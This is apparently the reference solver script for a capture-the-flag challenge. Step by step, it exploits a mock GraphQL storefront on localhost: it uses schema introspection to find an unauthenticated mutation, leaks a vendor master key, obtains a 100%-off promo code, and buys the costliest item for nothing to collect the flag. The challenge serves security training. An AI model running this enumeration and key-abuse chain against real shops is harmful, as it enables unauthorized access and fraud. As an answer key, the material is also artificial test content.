#!/usr/bin/env python3
"""
Reference solver for Used Goods of Tommorow (GraphQL enumeration).

The whole storefront (register, sign-in, balance, checkout) runs on one GraphQL
endpoint at /graphql with introspection left enabled. The flag requires
the deed to Lot #4042, the Founders' Vault and is priced at 1,000,000 credits
while a fresh FutureBank account opens with only 500, so it cannot be bought
honestly. The intended path:

    0. Register a FutureBank account (register mutation) -> get a bearer token,
       sent as `Authorization: Bearer <token>` on every later call.
    1. Introspect the schema -> find the vendor-only `promoCodes(vendorKey:)`
       query and the leftover beta mutation `vendorTerminalSync`.
    2. Call `vendorTerminalSync` -> it returns the vendor master key with no
       auth.
    3. Feed that key to `promoCodes(vendorKey:)` -> the promo table reveals
       FOUNDERS-100: 100% off any item.
    4. Purchasing the vault with the code 'FOUNDERS-100' grants the flag. 

Usage:
    python3 solve.py [BASE_URL]

    BASE_URL defaults to http://localhost:8025 (the docker-compose port).
    Requires:  pip install requests
"""

import sys

import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:8025"
GQL = BASE + "/graphql"

# A session carries the FutureBank bearer token in its Authorization header.
session = requests.Session()


def gql(query, variables=None):
    # POST a GraphQL document and return its `data` (raising on errors)
    r = session.post(GQL, json={"query": query, "variables": variables or {}})
    body = r.json()
    if body.get("errors"):
        raise SystemExit("[-] GraphQL error: %s" % body["errors"])
    return body["data"]


def stage_register():
    # Open a fresh FutureBank account and arm the session with its token
    data = gql('mutation($u: String!, $p: String!) '
               '{ register(username: $u, password: $p) '
               '  { success message token account { handle } } }',
               {"u": "solver-" + BASE[-4:], "p": "hunter2"})
    res = data["register"]
    if not res["success"]:
        data = gql('mutation($u: String!, $p: String!) '
                   '{ login(username: $u, password: $p) { success token } }',
                   {"u": "solver-" + BASE[-4:], "p": "hunter2"})
        res = data["login"]
    session.headers["Authorization"] = "Bearer " + res["token"]
    print("[+] Opened FutureBank account; bearer token armed")


def stage0_browse():
    # Confirm the prize exists and is unaffordable
    data = gql("{ myAccount { handle balanceCredits } "
               "  listings { id title priceCredits } }")
    bal = data["myAccount"]["balanceCredits"]
    prize = next(l for l in data["listings"] if l["id"] == "4042")
    print("[*] FutureBank balance: %d credits" % bal)
    print("[*] Prize: LOT #%s '%s' @ %d credits (cannot afford it honestly)"
          % (prize["id"], prize["title"], prize["priceCredits"]))


def stage1_introspect():
    # Enumerate mutation names from the schema — the discovery step
    data = gql("{ __schema { mutationType { fields { name } } } }")
    names = [f["name"] for f in data["__schema"]["mutationType"]["fields"]]
    print("[+] Introspection: mutations exposed -> %s" % ", ".join(names))
    if "vendorTerminalSync" not in names:
        raise SystemExit("[-] vendorTerminalSync not found — schema changed?")


def stage2_leak_key():
    # The leftover beta mutation hands back the vendor master key, no auth.
    data = gql('mutation { vendorTerminalSync(terminalId: "TERM-00") '
               '{ status firmware vendorKey } }')
    key = data["vendorTerminalSync"]["vendorKey"]
    print("[+] Leaked vendor master key -> %s" % key)
    return key


def stage3_discount(vendor_key):
    # Use the leaked key to disclose the promo table; grab the 100%-off code.
    data = gql("query($k: String!) { promoCodes(vendorKey: $k) "
               "{ code percentOff appliesTo } }", {"k": vendor_key})
    free = next(p for p in data["promoCodes"]
                if p["percentOff"] == 100 and p["appliesTo"] == "4042")
    print("[+] Disclosed promo code -> %s (%d%% off lot %s)"
          % (free["code"], free["percentOff"], free["appliesTo"]))
    return free["code"]


def stage4_buy_free(code):
    # Get the flag.
    data = gql('mutation($c: String) { placeOrder(listingId: "4042", promoCode: $c) '
               '{ success pricePaid message flag } }', {"c": code})
    receipt = data["placeOrder"]
    print("[+] Order: paid %d credits — %s" % (receipt["pricePaid"], receipt["message"]))
    if not receipt.get("flag"):
        raise SystemExit("[-] No flag on the receipt — was the price truly 0?")
    print("\n[*] FLAG: %s" % receipt["flag"])


def main():
    print("[*] Target: %s\n" % GQL)
    stage_register()
    stage0_browse()
    stage1_introspect()
    key = stage2_leak_key()
    code = stage3_discount(key)
    stage4_buy_free(code)


if __name__ == "__main__":
    main()
